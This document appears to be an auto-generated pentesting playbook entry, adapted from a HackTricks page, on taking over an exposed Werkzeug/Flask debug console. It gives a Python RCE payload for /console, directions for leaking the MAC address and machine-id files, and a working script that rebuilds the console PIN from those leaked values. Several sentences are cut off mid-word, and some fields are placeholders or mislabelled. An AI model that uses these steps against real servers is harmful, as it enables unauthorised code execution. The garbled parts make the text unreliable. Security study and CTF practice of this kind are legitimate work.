# Werkzeug / Flask Debug

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9653BEFC48FFD7D`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/werkzeug.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/werkzeug.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

If debug is active you could try to access to /console and gain RCE. There is also several exploits on the internet like this or one in metasploit.

## Concept

If debug is active you could try to access to /console and gain RCE. There is also several exploits on the internet like this or one in metasploit.

## Objective

Reproduce the documented solution for Werkzeug / Flask Debug and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Console RCE
- Werkzeug Console PIN Exploit
- private_bits
- private_bits`** (command 2)

## Tools

python, file, dig

## Phases

### exploitation: Console RCE

If debug is active you could try to access to /console and gain RCE. There is also several exploits on the internet like this or one in metasploit.

```python
__import__('os').popen('whoami').read();
```

### exploitation: Werkzeug Console PIN Exploit

Force a debug error page in the app to see this: A message regarding the "console locked" scenario is encountered when attempting to access Werkzeug's debug interface, indicating a requirement for a PIN to unlock the console. The suggestion is made to exploit the console PIN by analyzing the PIN generation algorithm in Werkzeug’s debug initialization file (init.py). The PIN generation mechanism can be studied from the Werkzeug source code repository, though it is advised to procure the actual se

**Expected:** The console is locked and needs to be unlocked by entering the PIN.
You can find the PIN printed out on the standard output of your
shell that runs the server

### analysis: **`private_bits`**

uuid.getnode(): Fetches the MAC address of the current machine, with str(uuid.getnode()) translating it into a decimal format. To determine the server's MAC address, one must identify the active network interface used by the app (e.g., ens3). In cases of uncertainty, leak /proc/net/arp to find the device ID, then extract the MAC address from /sys/class/net//address. Conversion of a hexadecimal MAC address to decimal can be performed as shown below: Example MAC address: 56:00:02:7a:23:ac print(0x

```python
def get_machine_id() -> t.Optional[t.Union[str, bytes]]:
    global _machine_id

    if _machine_id is not None:
        return _machine_id

    def _generate() -> t.Optional[t.Union[str, bytes]]:
        linux = b""

        # machine-id is stable across boots, boot_id is not.
        for filename in "/etc/machine-id", "/proc/sys/kernel/random/boot_id":
            try:
                with open(filename, "rb") as f:
                    value = f.readline().strip()
            except OSError:
                continue

            if value:
                linux += value
                break

        # Containers share the same machine id, add some cgroup
        # information. This is used outside containers too but should be
        # relatively stable across boots.
        try:
            with open("/proc/self/cgroup", "rb") as f:
                linux += f.readline().strip().rpartition(b"/")[2]
        except OSError:
            pass

        if linux:
            return linux

        # On OS X, use ioreg to get the computer's serial number.
        try:
```

**Expected:** output.

### analysis: **`private_bits`** (command 2)

uuid.getnode(): Fetches the MAC address of the current machine, with str(uuid.getnode()) translating it into a decimal format. To determine the server's MAC address, one must identify the active network interface used by the app (e.g., ens3). In cases of uncertainty, leak /proc/net/arp to find the device ID, then extract the MAC address from /sys/class/net//address. Conversion of a hexadecimal MAC address to decimal can be performed as shown below: Example MAC address: 56:00:02:7a:23:ac print(0x

```python
import hashlib
from itertools import chain
probably_public_bits = [
    'web3_user',  # username
    'flask.app',  # modname
    'Flask',  # getattr(app, '__name__', getattr(app.__class__, '__name__'))
    '/usr/local/lib/python3.5/dist-packages/flask/app.py'  # getattr(mod, '__file__', None),
]

private_bits = [
    '279275995014060',  # str(uuid.getnode()),  /sys/class/net/ens33/address
    'd4e6cb65d59544f3331ea0425dc555a1'  # get_machine_id(), /etc/machine-id
]

# h = hashlib.md5()  # Changed in https://werkzeug.palletsprojects.com/en/2.2.x/changes/#version-2-0-0
h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')
# h.update(b'shittysalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

**Expected:** output.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/werkzeug.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/werkzeug.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
